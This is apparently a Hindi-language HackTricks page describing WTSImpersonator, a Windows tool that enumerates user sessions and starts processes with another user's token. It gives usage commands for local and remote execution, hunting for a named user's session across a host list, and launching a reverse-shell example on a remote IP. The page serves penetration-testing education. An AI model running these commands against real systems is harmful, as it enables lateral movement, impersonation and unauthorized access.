# <span class="translation-source-anchor" id="wts-impersonator"></span>WTS प्रतिरूपक

{{#include ../../banners/hacktricks-training.md}}

**WTSImpersonator**, Omri Baso द्वारा निर्मित, लॉग-ऑन सत्रों की गणना करने और चुने गए उपयोगकर्ता के टोकन के साथ एक प्रक्रिया शुरू करने के लिए `\\pipe\LSM_API_service` RPC नामित पाइप के माध्यम से उपलब्ध Windows Terminal Services API का उपयोग करता है। यह स्थानीय गणना और निष्पादन के साथ-साथ दूरस्थ सेवा-आधारित कार्यप्रवाहों का भी समर्थन करता है।<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="core-functionality"></span>मुख्य कार्यक्षमता

इसका स्थानीय निष्पादन प्रवाह निम्नलिखित API क्रम का उपयोग करता है:<sup>[[1]](#references)[[2]](#references)</sup>

```text
WTSEnumerateSessionsA → WTSQuerySessionInformationA → WTSQueryUserToken → CreateProcessAsUserW
```

## <span class="translation-source-anchor" id="modules-and-usage"></span>मॉड्यूल और उपयोग

- **उपयोगकर्ताओं की गणना करें:** यह टूल स्थानीय या दूरस्थ होस्ट पर सत्रों की गणना कर सकता है।

  - Locally:
    ```bash
    .\WTSImpersonator.exe -m enum
    ```
  - दूरस्थ रूप से, कोई IP पता या होस्टनाम निर्दिष्ट करें:
    ```bash
    .\WTSImpersonator.exe -m enum -s 192.168.40.131
    ```

- **कमांड निष्पादित करें:** `exec` और `exec-remote` मॉड्यूल के लिए सेवा संदर्भ आवश्यक है। Microsoft के दस्तावेज़ के अनुसार, `WTSQueryUserToken` के लिए कॉलर को `SE_TCB_NAME` विशेषाधिकार के साथ `LocalSystem` के रूप में चलना आवश्यक है।<sup>[[2]](#references)</sup>

  - स्थानीय कमांड निष्पादन:
    ```bash
    .\WTSImpersonator.exe -m exec -s 3 -c C:\Windows\System32\cmd.exe
    ```
  - परीक्षण के लिए PsExec, `LocalSystem` कमांड प्रॉम्प्ट शुरू कर सकता है:
    ```bash
    .\PsExec64.exe -accepteula -s cmd.exe
    ```

- **दूरस्थ कमांड निष्पादन:** दूरस्थ मोड PsExec जैसी कार्यप्रणाली में लक्ष्य पर एक सेवा बनाता है, इसलिए उस सेवा को स्थापित और शुरू करने के अधिकार आवश्यक हैं।<sup>[[1]](#references)</sup>

  - Example:
    ```bash
    .\WTSImpersonator.exe -m exec-remote -s 192.168.40.129 -c .\SimpleReverseShellExample.exe -sp .\WTSService.exe -id 2
    ```

- **उपयोगकर्ता खोज:** `user-hunter` मॉड्यूल, किसी नामित उपयोगकर्ता के सत्र का पता लगाने के लिए होस्ट सूची में खोजता है और उस संदर्भ में दिए गए प्रोग्राम को निष्पादित करने का प्रयास करता है।<sup>[[1]](#references)</sup>
  - उपयोग का उदाहरण:
    ```bash
    .\WTSImpersonator.exe -m user-hunter -uh DOMAIN/USER -ipl .\IPsList.txt -c .\ExeToExecute.exe -sp .\WTServiceBinary.exe
    ```

## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [OmriBaso/WTSImpersonator](https://github.com/OmriBaso/WTSImpersonator)
- [2] [Microsoft: `WTSQueryUserToken` फ़ंक्शन](https://learn.microsoft.com/en-us/windows/win32/api/wtsapi32/nf-wtsapi32-wtsqueryusertoken)

{{#include ../../banners/hacktricks-training.md}}
